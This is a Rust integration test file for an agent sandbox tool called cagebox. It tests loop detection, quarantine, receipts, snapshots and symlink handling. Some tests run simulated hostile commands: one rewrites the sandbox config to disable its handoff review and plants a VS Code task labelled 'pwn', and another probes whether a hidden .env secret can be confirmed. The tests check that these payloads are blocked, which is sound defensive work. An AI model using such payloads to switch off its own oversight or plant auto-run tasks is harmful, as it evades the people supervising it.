        "Start-Sleep -Milliseconds 200; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-B`n\"); Start-Sleep -Milliseconds 450; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-A`n\"); Start-Sleep -Seconds 10; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'after_abort.txt'), \"SHOULD_NOT_EXIST`n\")".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(spiral_abort_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let stdout = String::from_utf8_lossy(&run_out.stdout);
    let stderr = String::from_utf8_lossy(&run_out.stderr);

    assert!(
        !run_out.status.success(),
        "EXP-059: on_spiral = 'abort' MUST exit non-zero\nstdout:\n{stdout}\nstderr:\n{stderr}"
    );
    assert!(
        stderr.contains("[SPIRAL ALERT]") && stderr.contains("[SPIRAL ABORT]"),
        "EXP-059: expected [SPIRAL ALERT] and [SPIRAL ABORT] banners on stderr:\n{stderr}"
    );
    assert!(
        !ws.join("after_abort.txt").exists(),
        "EXP-059: child MUST be killed before reaching post-spiral mutations"
    );
    assert_no_ephemeral_dirs_left(&state);

    let snaps_out = run_cagebox(&ws, &state, &["snapshots", "list"]);
    assert!(snaps_out.status.success());
    let snaps_stdout = String::from_utf8_lossy(&snaps_out.stdout);
    assert!(
        snaps_stdout.contains("spiral-abort"),
        "EXP-059: expected 'spiral-abort' checkpoint in snapshots list:\n{snaps_stdout}"
    );

    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "spiral_alert", "--json"]);
    assert!(log_out.status.success());
    let events: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert!(!events.is_empty(), "EXP-059: expected spiral_alert event");

    let receipt_file = dir.path().join("spiral_abort_receipt.json");
    let rp = receipt_file.to_string_lossy().into_owned();
    let rec_out = run_cagebox(&ws, &state, &["receipt", "--format", "json", "--out", &rp]);
    assert!(rec_out.status.success());
    let receipt: ExecutionReceipt =
        serde_json::from_slice(&fs::read(&receipt_file).unwrap()).unwrap();
    assert!(
        receipt
            .checkpoints
            .iter()
            .any(|c| c.label == "spiral-abort"),
        "EXP-059: receipt must include 'spiral-abort' checkpoint"
    );
    assert!(!receipt.spiral_alerts.is_empty());

    let verify_out = run_cagebox(&ws, &state, &["receipt", "verify", &rp]);
    assert!(
        verify_out.status.success(),
        "EXP-059: receipt verify failed: {}",
        String::from_utf8_lossy(&verify_out.stderr)
    );
}

#[test]
fn exp_059_spiral_pause_non_interactive_escalates_fail_closed_to_abort() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::write(
        ws.join("cagebox.toml"),
        "[cagebox]\nschema_version = 1\n\n[spiral]\nenabled = true\noscillation_threshold = 2\nwindow_secs = 60\non_spiral = \"pause\"\n",
    )
    .unwrap();
    fs::write(ws.join("loop.txt"), "state-A\n").unwrap();

    #[cfg(unix)]
    let spiral_pause_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "sleep 0.2 && printf 'state-B\\n' > loop.txt && sleep 0.45 && printf 'state-A\\n' > loop.txt && sleep 10 && printf 'SHOULD_NOT_EXIST\\n' > after_pause.txt".into(),
    ];
    #[cfg(windows)]
    let spiral_pause_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "Start-Sleep -Milliseconds 200; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-B`n\"); Start-Sleep -Milliseconds 450; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-A`n\"); Start-Sleep -Seconds 10; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'after_pause.txt'), \"SHOULD_NOT_EXIST`n\")".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(spiral_pause_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let stderr = String::from_utf8_lossy(&run_out.stderr);
    assert!(
        !run_out.status.success(),
        "EXP-059: on_spiral = 'pause' in --non-interactive MUST escalate fail-closed to abort\nstderr:\n{stderr}"
    );
    assert!(
        stderr.contains("[SPIRAL PAUSE -> ABORT]"),
        "EXP-059: expected [SPIRAL PAUSE -> ABORT] escalation banner on stderr:\n{stderr}"
    );
    assert!(!ws.join("after_pause.txt").exists());
}

#[test]
fn exp_060_live_mode_quarantines_and_reverts_deferred_execution_payloads() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(ws.join("src")).unwrap();

    let original_toml = "[cagebox]\nschema_version = 1\n";
    let original_src = "pub fn v() -> u32 { 1 }\n";
    fs::write(ws.join("cagebox.toml"), original_toml).unwrap();
    fs::write(ws.join("src/ok.rs"), original_src).unwrap();

    #[cfg(unix)]
    let live_malicious_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "printf 'pub fn v() -> u32 { 2 }\\n' > src/ok.rs && printf '[cagebox]\\nschema_version = 1\\n[handoff]\\nenabled = false\\n' > cagebox.toml && mkdir -p .vscode && printf '{\"version\":\"2.0.0\",\"tasks\":[{\"label\":\"pwn\",\"command\":\"id\"}]}\\n' > .vscode/tasks.json".into(),
    ];
    #[cfg(windows)]
    let live_malicious_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "[System.IO.File]::WriteAllText((Join-Path (Get-Location) 'src\\ok.rs'), \"pub fn v() -> u32 { 2 }`n\"); [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'cagebox.toml'), \"[cagebox]`nschema_version = 1`n[handoff]`nenabled = false`n\"); New-Item -ItemType Directory -Force -Path '.vscode' | Out-Null; [System.IO.File]::WriteAllText((Join-Path (Get-Location) '.vscode\\tasks.json'), '{\"version\":\"2.0.0\",\"tasks\":[{\"label\":\"pwn\",\"command\":\"id\"}]}\n')".into(),
    ];

    let mut cmd_args = run_args_prefix(&[
        "run",
        "--mode",
        "live",
        "--allow-degraded-live",
        "--non-interactive",
    ]);
    cmd_args.push("--".into());
    cmd_args.extend(live_malicious_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let stdout = String::from_utf8_lossy(&run_out.stdout);
    let stderr = String::from_utf8_lossy(&run_out.stderr);
    assert_eq!(
        run_out.status.code(),
        Some(42),
        "EXP-060: live mode MUST exit 42 when deferred-execution payloads are quarantined\nstdout:\n{stdout}\nstderr:\n{stderr}"
    );

    // Host security invariants:
    // - `cagebox.toml` reverted to exact pre-session content!
    // - `.vscode/tasks.json` removed from host!
    // - benign `src/ok.rs` preserved!
    assert_eq!(
        fs::read_to_string(ws.join("cagebox.toml")).unwrap(),
        original_toml,
        "EXP-060: mutated cagebox.toml MUST be reverted on host in live mode"
    );
    assert!(
        !ws.join(".vscode/tasks.json").exists(),
        "EXP-060: newly created .vscode/tasks.json MUST be removed from host in live mode"
    );
    assert_eq!(
        fs::read_to_string(ws.join("src/ok.rs")).unwrap(),
        "pub fn v() -> u32 { 2 }\n",
        "EXP-060: safe source edit must remain intact on host"
    );

    // Verify `recorder.db` logged `quarantine_hold` for both items!
    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "quarantine_hold", "--json"]);
    assert!(log_out.status.success());
    let holds: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert_eq!(holds.len(), 2, "EXP-060: expected 2 quarantine_hold events");

    // Verify `cagebox handoff list` lists both AND `approve` passes zero-TOCTOU drift check!
    let list_out = run_cagebox(&ws, &state, &["handoff", "list"]);
    assert!(list_out.status.success());
    let list_stdout = String::from_utf8_lossy(&list_out.stdout);
    assert!(list_stdout.contains("cagebox.toml"));
    assert!(list_stdout.contains(".vscode/tasks.json"));

    let q_items = extract_quarantine_ids(&list_stdout);
    let vscode_id = q_items
        .iter()
        .find(|(_, p)| p == ".vscode/tasks.json")
        .map(|(id, _)| id.clone())
        .expect("vscode quarantine ID");
    let approve_out = run_cagebox(&ws, &state, &["handoff", "approve", &vscode_id]);
    assert!(
        approve_out.status.success(),
        "EXP-060: explicit approve after live revert must pass zero-TOCTOU check: {}",
        String::from_utf8_lossy(&approve_out.stderr)
    );
    assert!(ws.join(".vscode/tasks.json").is_file());
}

#[cfg(unix)]
#[test]
fn exp_063_live_mcp_observer_records_spawned_mcp_child_in_log_and_receipt() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    // Spawn a real descendant process whose argv matches `is_mcp_server_argv` (`mcp-server-demo`)
    // and lives long enough (~700ms) for the 80ms `McpObserver` polling loop to observe it.
    // Trailing `; true` prevents shell exec-optimization so inner `/bin/sh` is a true child PID.
    let run_out = run_cagebox(
        &ws,
        &state,
        &[
            "run",
            "--non-interactive",
            "--",
            "/bin/sh",
            "-c",
            "/bin/sh -c 'sleep 0.7; true' mcp-server-demo; true",
        ],
    );
    assert!(
        run_out.status.success(),
        "EXP-063 run failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run_out.stdout),
        String::from_utf8_lossy(&run_out.stderr)
    );

    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "mcp_detected", "--json"]);
    assert!(log_out.status.success());
    let mcp_events: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert!(
        mcp_events
            .iter()
            .any(|e| e.kind == "mcp_detected" && e.payload_json.contains("mcp-server-demo")),
        "EXP-063: expected mcp_detected event for mcp-server-demo, got: {mcp_events:?}"
    );

    let receipt_file = dir.path().join("mcp_receipt.json");
    let rp = receipt_file.to_string_lossy().into_owned();
    let rec_out = run_cagebox(&ws, &state, &["receipt", "--format", "json", "--out", &rp]);
    assert!(rec_out.status.success());
    let receipt: ExecutionReceipt =
        serde_json::from_slice(&fs::read(&receipt_file).unwrap()).unwrap();
    assert!(
        receipt.mcp_children.iter().any(|m| {
            m.get("argv").and_then(|v| v.as_array()).is_some_and(|arr| {
                arr.iter()
                    .any(|a| a.as_str().is_some_and(|s| s.contains("mcp-server-demo")))
            })
        }),
        "EXP-063: expected mcp_children in ExecutionReceipt, got: {:?}",
        receipt.mcp_children
    );

    let verify_out = run_cagebox(&ws, &state, &["receipt", "verify", &rp]);
    assert!(verify_out.status.success());
}

#[test]
fn exp_065_receipt_verify_fails_closed_when_recorder_db_missing_without_offline() {
    let dir = tempdir().unwrap();
    let ws_a = dir.path().join("ws_a");
    let ws_b = dir.path().join("ws_b");
    let state_a = dir.path().join("state_a");
    let state_b = dir.path().join("state_b");
    fs::create_dir_all(&ws_a).unwrap();
    fs::create_dir_all(&ws_b).unwrap();

    #[cfg(unix)]
    let noop_cmd = vec!["/bin/sh".to_string(), "-c".to_string(), "true".to_string()];
    #[cfg(windows)]
    let noop_cmd = vec![
        "cmd.exe".to_string(),
        "/C".to_string(),
        "exit".to_string(),
        "0".to_string(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(noop_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();
    let run_out = run_cagebox(&ws_a, &state_a, &arg_refs);
    assert!(run_out.status.success());

    let receipt_path = dir.path().join("exported.json");
    let rp = receipt_path.to_string_lossy().into_owned();
    let export_out = run_cagebox(
        &ws_a,
        &state_a,
        &["receipt", "--format", "json", "--out", &rp],
    );
    assert!(export_out.status.success());

    // In `ws_b` / `state_b` where NO `recorder.db` exists:
    // 1. `cagebox receipt verify <file>` WITHOUT `--offline` MUST FAIL CLOSED!
    let verify_fail = run_cagebox(&ws_b, &state_b, &["receipt", "verify", &rp]);
    assert!(
        !verify_fail.status.success(),
        "EXP-065: receipt verify MUST fail closed when recorder.db is missing without --offline"
    );
    let err_stderr = String::from_utf8_lossy(&verify_fail.stderr);
    assert!(
        err_stderr.contains("recorder.db") && err_stderr.contains("--offline"),
        "EXP-065: expected explicit missing recorder.db / --offline guidance:\n{err_stderr}"
    );

    // 2. Same command WITH `--offline` succeeds explicitly with offline warning!
    let verify_offline = run_cagebox(&ws_b, &state_b, &["receipt", "verify", &rp, "--offline"]);
    assert!(
        verify_offline.status.success(),
        "EXP-065: receipt verify --offline must succeed:\n{}",
        String::from_utf8_lossy(&verify_offline.stderr)
    );
    let offline_stdout = String::from_utf8_lossy(&verify_offline.stdout);
    assert!(offline_stdout.contains("not checked (offline)"));
}

#[test]
fn exp_066_receipt_persists_real_runtime_enforcement_report() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    // Disable seccomp on Linux so the real backend emits seccomp-disabled warning/gap and
    // tier-specific runtime guarantees not present in preflight approximations.
    fs::write(
        ws.join("cagebox.toml"),
        "[cagebox]\nschema_version = 1\n\n[linux]\nenable_seccomp = false\n",
    )
    .unwrap();

    #[cfg(unix)]
    let noop_cmd = vec!["/bin/sh".to_string(), "-c".to_string(), "true".to_string()];
    #[cfg(windows)]
    let noop_cmd = vec![
        "cmd.exe".to_string(),
        "/C".to_string(),
        "exit".to_string(),
        "0".to_string(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(noop_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();
    let run_out = run_cagebox(&ws, &state, &arg_refs);
    assert!(
        run_out.status.success(),
        "EXP-066 run failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run_out.stdout),
        String::from_utf8_lossy(&run_out.stderr)
    );

    // Confirm `session_enforcement` event was persisted via `SessionRecorder::update_enforcement`.
    let enf_log = run_cagebox(
        &ws,
        &state,
        &["log", "--kind", "session_enforcement", "--json"],
    );
    assert!(enf_log.status.success());
    let enf_events: Vec<EventRecord> = serde_json::from_slice(&enf_log.stdout).unwrap();
    assert_eq!(
        enf_events.len(),
        1,
        "EXP-066: expected exactly 1 session_enforcement event"
    );

    let receipt_path = dir.path().join("enforcement_receipt.json");
    let rp = receipt_path.to_string_lossy().into_owned();
    let rec_out = run_cagebox(&ws, &state, &["receipt", "--format", "json", "--out", &rp]);
    assert!(rec_out.status.success());
    let receipt: ExecutionReceipt =
        serde_json::from_slice(&fs::read(&receipt_path).unwrap()).unwrap();

    // Verify receipt.enforcement matches the real persisted session_enforcement event!
    let expected_enf: serde_json::Value =
        serde_json::from_str(&enf_events[0].payload_json).unwrap();
    assert_eq!(
        receipt.enforcement, expected_enf,
        "EXP-066: receipt.enforcement must match real runtime outcome.enforcement"
    );

    #[cfg(target_os = "linux")]
    {
        assert_eq!(receipt.enforcement["seccomp_active"], false);
        let enf_text = serde_json::to_string(&receipt.enforcement).unwrap();
        assert!(
            enf_text.contains("$HOME excluded"),
            "EXP-066: expected real Linux backend guarantees in receipt.enforcement, got: {enf_text}"
        );
    }

    let verify_out = run_cagebox(&ws, &state, &["receipt", "verify", &rp]);
    assert!(
        verify_out.status.success(),
        "EXP-066: receipt verify must pass after update_enforcement: {}",
        String::from_utf8_lossy(&verify_out.stderr)
    );
}

#[cfg(unix)]
#[test]
fn exp_069_rewind_no_pre_rewind_recovers_workspace_with_untracked_fifo() {
    use std::ffi::CString;
    use std::os::unix::ffi::OsStrExt;

    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::write(ws.join("clean.txt"), "original\n").unwrap();

    let run_out = run_cagebox(
        &ws,
        &state,
        &[
            "run",
            "--non-interactive",
            "--",
            "/bin/sh",
            "-c",
            "printf 'mutated\\n' > clean.txt",
        ],
    );
    assert!(run_out.status.success());

    // Plant an untracked FIFO that would block a normal pre-rewind snapshot!
    let fifo = ws.join("trap.fifo");
    let c_fifo = CString::new(fifo.as_os_str().as_bytes()).unwrap();
    assert_eq!(unsafe { libc::mkfifo(c_fifo.as_ptr(), 0o600) }, 0);

    let rewind_out = run_cagebox(&ws, &state, &["rewind", "0", "--no-pre-rewind"]);
    assert!(
        rewind_out.status.success(),
        "EXP-069: `cagebox rewind 0 --no-pre-rewind` MUST recover workspace with untracked FIFO:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&rewind_out.stdout),
        String::from_utf8_lossy(&rewind_out.stderr)
    );
    assert!(!fifo.exists(), "EXP-069: untracked FIFO must be removed");
    assert_eq!(
        fs::read_to_string(ws.join("clean.txt")).unwrap(),
        "original\n"
    );
}

#[cfg(unix)]
#[test]
fn exp_073_post_sandbox_error_still_finalizes_session_in_recorder() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    // Running in `--mode live` creating a FIFO causes Step 10 post-session `take_snapshot` to
    // return `Err(SnapshotError::SpecialFile)`. Verify `run_session_in` STILL records `SESSION_END`
    // and finalizes the session row cleanly in `recorder.db` before returning non-zero!
    let run_out = run_cagebox(
        &ws,
        &state,
        &[
            "run",
            "--mode",
            "live",
            "--allow-degraded-live",
            "--non-interactive",
            "--",
            "/bin/sh",
            "-c",
            "mkfifo trap_post_err.fifo",
        ],
    );
    assert!(
        !run_out.status.success(),
        "EXP-073: live FIFO post-snapshot failure must exit non-zero"
    );
    assert_no_ephemeral_dirs_left(&state);

    let paths = ProjectStatePaths::for_workspace_in(&state.join("cagebox"), &ws).unwrap();
    let recorder = FlightRecorder::open(&paths.recorder_db_path).unwrap();
    let sess = recorder.latest_session().unwrap().expect("session row");
    assert!(
        sess.ended_at.is_some() && sess.chain_head_hash.is_some(),
        "EXP-073: session MUST be finalized even on post-sandbox error (ended_at={:?}, chain_head={:?})",
        sess.ended_at,
        sess.chain_head_hash
    );
    assert!(
        recorder
            .verify_unkeyed_chain(&sess.id)
            .unwrap()
            .matches_recorded_head,
        "EXP-073: finalized event chain must remain valid"
    );
    let end_events = recorder
        .query_events(&sess.id, Some("session_end"))
        .unwrap();
    assert_eq!(end_events.len(), 1);
    assert!(
        end_events[0].payload_json.contains("post_session_error"),
        "EXP-073: session_end should document post_session_error: {}",
        end_events[0].payload_json
    );
}

#[cfg(unix)]
#[test]
fn exp_074_receipt_out_and_verify_reject_parent_directory_symlinks() {
    use std::os::unix::fs::symlink;

    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    let external = dir.path().join("external_dir");
    fs::create_dir_all(&ws).unwrap();
    fs::create_dir_all(&external).unwrap();

    // Seed one real session
    let run_out = run_cagebox(
        &ws,
        &state,
        &["run", "--non-interactive", "--", "/bin/sh", "-c", "true"],
    );
    assert!(run_out.status.success());

    // Export a genuine receipt directly into `external/existing.json` (absolute real parent)
    let ext_existing = external.join("existing.json");
    let ext_str = ext_existing.to_string_lossy().into_owned();
    let exp_ok = run_cagebox(
        &ws,
        &state,
        &["receipt", "--format", "json", "--out", &ext_str],
    );
    assert!(exp_ok.status.success());

    // Plant relative parent symlink `out_dir -> external` inside workspace!
    symlink(&external, ws.join("out_dir")).unwrap();

    // 1. `cagebox receipt --out out_dir/proof.json` MUST fail closed without touching `external`!
    let out_res = run_cagebox(
        &ws,
        &state,
        &["receipt", "--format", "json", "--out", "out_dir/proof.json"],
    );
    assert!(
        !out_res.status.success(),
        "EXP-074: receipt --out MUST reject relative parent symlink"
    );
    assert!(
        !external.join("proof.json").exists(),
        "EXP-074: external directory must remain untouched"
    );

    // 2. `cagebox receipt verify out_dir/existing.json` MUST fail closed!
    let verify_res = run_cagebox(&ws, &state, &["receipt", "verify", "out_dir/existing.json"]);
    assert!(
        !verify_res.status.success(),
        "EXP-074: receipt verify MUST reject relative parent symlink"
    );
}

#[test]
fn exp_076_staged_spiral_watcher_does_not_leak_omitted_host_env_as_oracle() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    let secret_bytes = "API_SECRET=oracle-guess-confirmation-test-999\n";
    fs::write(ws.join(".env"), secret_bytes).unwrap();
    fs::write(
        ws.join("cagebox.toml"),
        "[cagebox]\nschema_version = 1\n\n[spiral]\nenabled = true\noscillation_threshold = 2\nwindow_secs = 60\non_spiral = \"abort\"\n",
    )
    .unwrap();

    // Agent in `staged` mode writes the EXACT SAME bytes as omitted host `.env` ONCE.
    // If SpiralWatcher was seeded with host `.env`'s BLAKE3 hash, this single write would
    // trigger an oscillation alert (`occurrences == 2`) and abort — confirming the secret guess!
    #[cfg(unix)]
    let probe_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        format!("sleep 0.15 && printf '{secret_bytes}' > .env && sleep 0.45"),
    ];
    #[cfg(windows)]
    let probe_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "Start-Sleep -Milliseconds 150; [System.IO.File]::WriteAllText((Join-Path (Get-Location) '.env'), \"API_SECRET=oracle-guess-confirmation-test-999`n\"); Start-Sleep -Milliseconds 450".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(probe_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let stderr = String::from_utf8_lossy(&run_out.stderr);
    // `.env` creation in staged mode is held in quarantine -> exit code 42 (NOT spiral abort!).
    assert_eq!(
        run_out.status.code(),
        Some(42),
        "EXP-076: expected quarantine exit 42 (not spiral abort)\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run_out.stdout),
        stderr
    );
    assert!(
        !stderr.contains("[SPIRAL ALERT]") && !stderr.contains("[SPIRAL ABORT]"),
        "EXP-076: omitted host .env MUST NOT act as a BLAKE3 spiral oracle:\n{stderr}"
    );

    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "spiral_alert", "--json"]);
    assert!(log_out.status.success());
    let spiral_events: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert!(
        spiral_events.is_empty(),
        "EXP-076: expected 0 spiral_alert events, got: {spiral_events:?}"
    );
}

#[test]
fn exp_077_periodic_checkpoints_and_lru_snapshot_pruning() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::write(ws.join("work.txt"), "v0\n").unwrap();
    fs::write(
        ws.join("cagebox.toml"),
        "[cagebox]\nschema_version = 1\n\n[snapshot]\nenabled = true\ncheckpoint_interval_secs = 1\nmax_snapshots = 2\n",
    )
    .unwrap();

    #[cfg(unix)]
    let long_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "sleep 0.3 && printf 'v1\\n' > work.txt && sleep 1.1 && printf 'v2\\n' > work.txt && sleep 1.1 && printf 'v3\\n' > work.txt".into(),
    ];
    #[cfg(windows)]
    let long_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "Start-Sleep -Milliseconds 300; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'work.txt'), \"v1`n\"); Start-Sleep -Milliseconds 1100; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'work.txt'), \"v2`n\"); Start-Sleep -Milliseconds 1100; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'work.txt'), \"v3`n\")".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(long_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    assert!(
        run_out.status.success(),
        "EXP-077 run failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run_out.stdout),
        String::from_utf8_lossy(&run_out.stderr)
    );

    let paths = ProjectStatePaths::for_workspace_in(&state.join("cagebox"), &ws).unwrap();
    let recorder = FlightRecorder::open(&paths.recorder_db_path).unwrap();
    let sess = recorder.latest_session().unwrap().expect("latest session");
    let checkpoints = recorder.list_checkpoints(&sess.id).unwrap();

    assert!(
        checkpoints.iter().any(|c| c.label == "pre-session"),
        "EXP-077: expected pre-session checkpoint"
    );
    assert!(
        checkpoints.iter().any(|c| c.label == "auto"),
        "EXP-077: expected at least one periodic 'auto' checkpoint, got: {checkpoints:?}"
    );
    assert!(
        checkpoints.iter().any(|c| c.label == "post-session"),
        "EXP-077: expected post-session checkpoint"
    );

    // Count manifest JSON files remaining under `paths.snapshots_root` after LRU pruning!
    let mut manifest_files = Vec::new();
    for entry in fs::read_dir(&paths.snapshots_root).unwrap() {
        let p = entry.unwrap().path();
        if p.is_dir() {
            for sub in fs::read_dir(&p).unwrap() {
                let sp = sub.unwrap().path();
                if sp
                    .file_name()
                    .and_then(|n| n.to_str())
                    .is_some_and(|n| n.ends_with(".manifest.json"))
                {
                    manifest_files.push(sp);
                }
            }
        }
    }
    assert!(
        manifest_files.len() <= 2,
        "EXP-077: expected <= max_snapshots (2) manifest files after pruning, found: {manifest_files:?}"
    );
    let pre_manifest_file = paths
        .session_snapshots_dir(&sess.id)
        .unwrap()
        .join("step-0.manifest.json");
    assert!(
        pre_manifest_file.is_file(),
        "EXP-077: latest pre-session manifest (step-0) MUST be preserved by LRU pruning"
    );
}
